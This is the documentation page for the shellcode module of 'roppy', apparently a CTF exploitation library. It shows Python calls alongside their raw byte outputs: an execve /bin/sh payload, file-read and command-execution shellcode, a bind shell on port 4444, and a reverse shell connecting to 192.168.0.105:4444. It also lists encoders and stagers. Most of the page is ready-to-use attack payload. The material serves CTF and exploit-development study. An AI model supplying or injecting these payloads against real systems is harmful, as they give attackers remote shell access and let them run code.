# `roppy.shellcode.shellcode` - Use preloaded shellcode and save time

`roppy` has some of the common shellcodes which can be accessed and edited as required. We can do that by:


## Module Members

### `shellocde(arch)`

You have to create an object by defining an architecture of the shellcodes you wan to use. 

> `arch` can either be `i386` or `amd64`, these are the only supported ones "yet".
```py
>>> from roppy import *
>>> # 32 bit shellcodes
>>> sh = shellcode("i386")
>>> # Similaryly, you can do
>>> sh = shellcode("amd64")
```
This will select the architecture `i386` and hence their associated shellcodes can be accessed by:-

#### `execve`

This will provide an `execve("/bin/sh", 0, 0)` shellcode of defined architecture.

```py
>>> sh.execve()
b'\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x50\x53\x89\xe1\xb0\x0b\xcd\x80'
```

#### `readile(filename: str)`

This will give the shellcode which will read the provided `filename`.

```py
>>> sh.readfile("/flag")
b'\xeb-[1\xc9\x8a\x0bC\x88,\x0b1\xc9\x8dA\x05\xcd\x80\x93\x91\x8dP\x01\xc1\xe2\x0cj\x03X\xcd\x80\x92j\x01[j\x04X\xcd\x801\xdb\x8dC\x01\xcd\x80\xe8\xce\xff\xff\xff\x05/flag'
```

#### `exec_command(command: str)`

This will provide a shellcode which will execute the given `command`:-

```py
>>> sh.exec_command("cat /flag")
b'\xeb)^1\xc9\x8a\x0eF\x88,\x0ej\x0bX\x99Rfh-c\x89\xe1Rh//shh/bin\x89\xe3RVQS\x89\xe1\xcd\x80\xe8\xd2\xff\xff\xff\tcat /flag'
```

#### `binshell(port: int)`

This will return a shellcode which will bind a shell to given `port`:-

```py
>>> sh.bind_shell(4444)
b'1\xdb\xf7\xe3SCSj\x02\x89\xe1\xb0f\xcd\x80[^Rfh\x11\\fj\x02j\x10QP\x89\xe1jfX\xcd\x80\x89A\x04\xb3\x04\xb0f\xcd\x80C\xb0f\xcd\x80\x93Yj?X\xcd\x80Iy\xf8h//shh/bin\x89\xe3PS\x89\xe1\xb0\x0b\xcd\x80'
```

#### `reverse_shell(host: str, port: int)`

This will return a shellcode which can be used to spawn a reverse with give `host` and `port`:-

```py
>>> sh.reverse_shell("192.168.0.105", 4444)
b'1\xdb\xf7\xe3SCSj\x02\x89\xe1\xb0f\xcd\x80\x93Y\xb0?\xcd\x80Iy\xf9h\xc0\xa8\x00ifh\x11\\fj\x02\x89\xe1\xb0fPQS\xb3\x03\x89\xe1\xcd\x80Rh//shh/bin\x89\xe3RS\x89\xe1\xb0\x0b\xcd\x80'
```

#### Other shellcode include

* `xor(key: str)`
* `dup(fd: int)`
* `alnum_stage(reg: str)`
* `mmap_stager()`
* `readdir(path: str)`
